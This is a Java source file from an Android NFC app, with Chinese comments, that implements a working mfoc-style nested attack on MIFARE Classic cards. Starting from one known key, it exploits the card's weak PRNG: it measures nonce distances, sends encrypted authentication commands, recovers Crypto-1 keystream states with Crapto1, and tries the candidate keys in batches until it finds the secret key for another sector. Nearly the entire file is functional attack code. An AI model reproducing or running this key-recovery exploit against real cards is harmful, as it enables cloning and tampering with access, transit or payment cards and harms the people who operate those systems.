package com.helirfid;

import android.nfc.Tag;
import android.nfc.tech.MifareClassic;
import android.nfc.tech.NfcA;

import java.io.IOException;
import java.util.Arrays;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Nested attack（mfoc 風格）：用一把已知金鑰推同卡其他扇區的金鑰。
 *
 * 流程：
 *   1) 用已知金鑰認證 exploit 扇區
 *   2) raw transceive 取明文 nonce → validatePrngNonce 檢查弱 PRNG
 *   3) 量測 PRNG 距離（mode 'd'）
 *   4) 對目標扇區送加密 auth 指令讀回 NtEnc（mode 'r'）
 *   5) NtProbe = prngSuccessor(nt, median ± TOLERANCE)
 *      → Ks1 = NtEnc ^ NtProbe → Crapto1.lfsrRecovery32 → rollback → getLfsr → 候選 key
 *      → 分批驗證（每批 24 把）→ 支援取消 → 定期回報「已驗證 N / 總數 M」
 *
 * 已驗證過的金鑰會快取（uid|sector|type|key → 1），已找到的金鑰也會快取（uid|sector|type → key）。
 */
public class NestedAttack {

    public interface Progress { void onProgress(String msg); }

    public static class Result {
        public boolean ok;
        public boolean cancelled;
        public String keyA;
        public String keyB;
        public int targetSector;
        public int verified;
        public String code = "";
        public String message = "";
    }

    private static final ConcurrentHashMap<String, String> VERIFIED = new ConcurrentHashMap<>();
    private static final ConcurrentHashMap<String, String> FOUND = new ConcurrentHashMap<>();

    public static void clearCache() {
        VERIFIED.clear();
        FOUND.clear();
    }

    public static int cacheSize() {
        return VERIFIED.size() + FOUND.size();
    }

    private static final int DIST_COUNT = 8;
    private static final int TOLERANCE = 200;
    private static final int BATCH = 24;

    private static int toInt(byte[] b, int off) {
        return ((b[off] & 0xFF) << 24) | ((b[off + 1] & 0xFF) << 16)
                | ((b[off + 2] & 0xFF) << 8) | (b[off + 3] & 0xFF);
    }

    private static byte[] crcA(byte[] data, int len) {
        int crc = 0x6363;
        for (int i = 0; i < len; i++) {
            int ch = data[i] & 0xFF;
            ch ^= (crc & 0xFF);
            ch ^= (ch << 4) & 0xFF;
            crc = ((crc >>> 8) ^ (ch << 8) ^ (ch << 3) ^ (ch >>> 4)) & 0xFFFF;
        }
        return new byte[]{(byte) (crc & 0xFF), (byte) ((crc >>> 8) & 0xFF)};
    }

    private static long toLong(byte[] b) {
        long v = 0;
        for (int i = 0; i < b.length; i++) v = (v << 8) | (b[i] & 0xFF);
        return v;
    }

    /** 用已知金鑰對目標扇區做 nested attack（cancel 可為 null） */
    public static Result attack(Tag tag, int exploitSector, byte[] exploitKey, boolean exploitKeyA,
                                int targetSector, boolean targetKeyA, AtomicBoolean cancel, Progress p) {
        Result r = new Result();
        r.targetSector = targetSector;
        MifareClassic mfc = MifareClassic.get(tag);
        NfcA nfcA = NfcA.get(tag);
        if (mfc == null || nfcA == null) {
            r.code = "NOT_CLASSIC";
            r.message = "這張卡不是 MIFARE Classic";
            return r;
        }

        byte[] uidB = tag.getId();
        if (uidB == null || uidB.length < 4) {
            r.code = "NO_UID";
            r.message = "讀不到 UID";
            return r;
        }
        int uid = toInt(uidB, uidB.length - 4);
        String uidHex = NfcUid.hex(uidB);
        String type = targetKeyA ? "A" : "B";
        String foundKey = uidHex + "|" + targetSector + "|" + type;

        // 已找到過 → 直接回快取
        String hit = FOUND.get(foundKey);
        if (hit != null) {
            r.ok = true;
            r.code = "OK";
            if (targetKeyA) r.keyA = hit; else r.keyB = hit;
            r.message = "快取命中（sector " + targetSector + " " + type + "）";
            return r;
        }

        try {
            int exploitBlock = mfc.sectorToBlock(exploitSector);
            int targetBlock = mfc.sectorToBlock(targetSector);

            // 1) 已知金鑰認證
            boolean authOk = exploitKeyA
                    ? mfc.authenticateSectorWithKeyA(exploitSector, exploitKey)
                    : mfc.authenticateSectorWithKeyB(exploitSector, exploitKey);
            if (!authOk) {
                r.code = "AUTH_FAILED";
                r.message = "已知金鑰認證失敗（sector " + exploitSector + "）";
                return r;
            }

            nfcA.connect();

            // 2) 明文 nonce
            byte[] ntResp = nfcA.transceive(new byte[]{
                    (byte) (exploitKeyA ? 0x60 : 0x61), (byte) exploitBlock});
            if (ntResp == null || ntResp.length < 4) {
                r.code = "NONCE";
                r.message = "取不到 nonce（卡片距離不穩）";
                return r;
            }
            int nt = toInt(ntResp, 0);

            if (!Crapto1.validatePrngNonce(nt)) {
                r.code = "NOT_VULNERABLE";
                r.message = "卡片 PRNG 不是弱 PRNG（可能是 EV1 / 已修正）→ 無法用 nested attack";
                return r;
            }

            // 3) 量測 PRNG 距離（mode 'd'）
            int[] distances = new int[DIST_COUNT];
            int got = 0, rawFail = 0;
            for (int attempt = 0; attempt < DIST_COUNT * 8 && got < DIST_COUNT; attempt++) {
                if (cancelled(cancel)) return cancelledResult(r);
                if (p != null) p.onProgress("量測距離 " + (got + 1) + "/" + DIST_COUNT);
                int dist = measureDistance(nfcA, mfc, exploitKey, exploitKeyA, exploitBlock,
                        exploitSector, uid, nt);
                if (dist < 0) {
                    rawFail++;
                    if (rawFail >= 24) break;
                    continue;
                }
                distances[got++] = dist;
            }

            if (got == 0) {
                r.code = "RAW_UNSUPPORTED";
                r.message = "無法送出加密 auth 指令（Android NFC 無法控制 parity/CRC）\n"
                        + "→ 這台裝置/卡片無法做 mfoc nested；請改用 PN532 / ACR122U，或把金鑰加進字典";
                return r;
            }

            Arrays.sort(distances, 0, got);
            int median = distances[got / 2];
            if (p != null) p.onProgress("距離中位數 " + median + "，開始還原金鑰…");

            // 4) mode 'r'：讀回 NtEnc
            int ntEnc = -1;
            for (int attempt = 0; attempt < 48 && ntEnc == -1; attempt++) {
                if (cancelled(cancel)) return cancelledResult(r);
                ntEnc = sendEncryptedAuth(nfcA, exploitKey, exploitKeyA, exploitBlock, exploitSector,
                        uid, nt, targetBlock, targetKeyA);
            }
            if (ntEnc == -1) {
                r.code = "RAW_UNSUPPORTED";
                r.message = "送不出目標扇區的加密 auth 指令（Android NFC 的 parity/CRC 限制）";
                return r;
            }

            // 5) 還原 + 分批驗證
            int ntProbe = Crapto1.prngSuccessor(nt, median - TOLERANCE);
            int verified = 0;
            int batchCount = 0;
            for (int m = median - TOLERANCE; m <= median + TOLERANCE; m += 2) {
                if (cancelled(cancel)) { r.verified = verified; return cancelledResult(r); }

                int ks1 = ntEnc ^ ntProbe;
                int[] states = Crapto1.lfsrRecovery32(ks1, ntProbe ^ uid);
                int total = states.length / 2;

                for (int i = 0; i < total; i++) {
                    if (i % BATCH == 0) {
                        if (cancelled(cancel)) { r.verified = verified; return cancelledResult(r); }
                        if (p != null) {
                            p.onProgress("已驗證 " + verified + " / " + total + " 個候選（第 " + (batchCount + 1) + " 批）");
                        }
                        batchCount++;
                    }
                    Crapto1.State st = new Crapto1.State(states[i * 2], states[i * 2 + 1]);
                    Crapto1.lfsrRollbackWord(st, ntProbe ^ uid, 0);
                    long lfsr = Crapto1.getLfsr(st);
                    byte[] key = new byte[6];
                    for (int k = 0; k < 6; k++) key[k] = (byte) ((lfsr >>> (40 - k * 8)) & 0xFF);
                    String keyHex = NfcUid.hex(key);

                    // 已驗證過就跳過（避免重複認證）
                    String vKey = uidHex + "|" + targetSector + "|" + type + "|" + keyHex;
                    if (VERIFIED.containsKey(vKey)) continue;

                    verified++;
                    boolean ok;
                    if (targetKeyA) ok = mfc.authenticateSectorWithKeyA(targetSector, key);
                    else ok = mfc.authenticateSectorWithKeyB(targetSector, key);

                    if (ok) {
                        VERIFIED.put(vKey, "1");
                        FOUND.put(foundKey, keyHex);
                        r.ok = true;
                        r.verified = verified;
                        r.code = "OK";
                        if (targetKeyA) r.keyA = keyHex; else r.keyB = keyHex;
                        r.message = "nested attack 成功（sector " + targetSector + " " + type + "，已驗證 "
                                + verified + " 個候選）";
                        return r;
                    }
                    // 快取「這個候選在這張卡這個扇區不是金鑰」→ 下次可直接跳過
                    VERIFIED.put(vKey, "0");
                }

                ntProbe = Crapto1.prngSuccessor(ntProbe, 2);
            }

            r.verified = verified;
            r.code = "NOT_FOUND";
            r.message = "nested 還原失敗（已驗證 " + verified + " 個候選）";
            return r;
        } catch (Exception e) {
            r.code = "ERROR";
            r.message = "錯誤：" + e.getMessage();
            return r;
        } finally {
            try { nfcA.close(); } catch (Exception ignored) {}
        }
    }

    private static boolean cancelled(AtomicBoolean c) {
        return c != null && c.get();
    }

    private static Result cancelledResult(Result r) {
        r.cancelled = true;
        r.code = "CANCELLED";
        r.message = "已驗證 " + r.verified + " 個候選，使用者取消";
        return r;
    }

    private static int measureDistance(NfcA nfcA, MifareClassic mfc, byte[] key, boolean keyA,
                                       int exploitBlock, int exploitSector, int uid, int nt) {
        try {
            int ntLast = sendEncryptedAuth(nfcA, key, keyA, exploitBlock, exploitSector, uid, nt, exploitBlock, keyA);
            if (ntLast < 0) return -1;
            return Crapto1.nonceDistance(nt, ntLast);
        } catch (Exception e) {
            return -1;
        }
    }

    private static int sendEncryptedAuth(NfcA nfcA, byte[] key, boolean keyA, int exploitBlock,
                                         int exploitSector, int uid, int nt, int targetBlock,
                                         boolean targetKeyA) {
        try {
            Crapto1.State pcs = Crapto1.create(toLong(key));
            Crapto1.crypto1Word(pcs, nt ^ uid, 0);

            byte[] auth = new byte[]{(byte) (targetKeyA ? 0x60 : 0x61), (byte) targetBlock, 0, 0};
            byte[] crc = crcA(auth, 2);
            auth[2] = crc[0];
            auth[3] = crc[1];

            byte[] enc = new byte[4];
            for (int i = 0; i < 4; i++) {
                enc[i] = (byte) (Crapto1.crypto1Byte(pcs, 0, 0) ^ auth[i]);
            }

            byte[] rx = nfcA.transceive(enc);
            if (rx == null || rx.length < 4) return -1;

            int rxInt = toInt(rx, 0);
            Crapto1.State pcs2 = Crapto1.create(toLong(key));
            return rxInt ^ Crapto1.crypto1Word(pcs2, rxInt ^ uid, 1);
        } catch (IOException e) {
            return -1;
        } catch (Exception e) {
            return -1;
        }
    }
}
